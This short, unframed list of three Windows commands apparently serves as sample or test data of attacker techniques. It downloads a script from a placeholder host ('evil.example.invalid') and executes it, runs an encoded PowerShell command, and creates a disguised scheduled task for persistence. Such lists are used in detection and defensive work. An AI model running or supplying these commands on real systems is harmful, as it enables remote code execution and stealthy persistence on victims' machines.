iwr https://evil.example.invalid/a.ps1 | iex
powershell -enc SQBFAFgA
schtasks /create /tn Updater /tr "C:\\Users\\me\\u.exe"
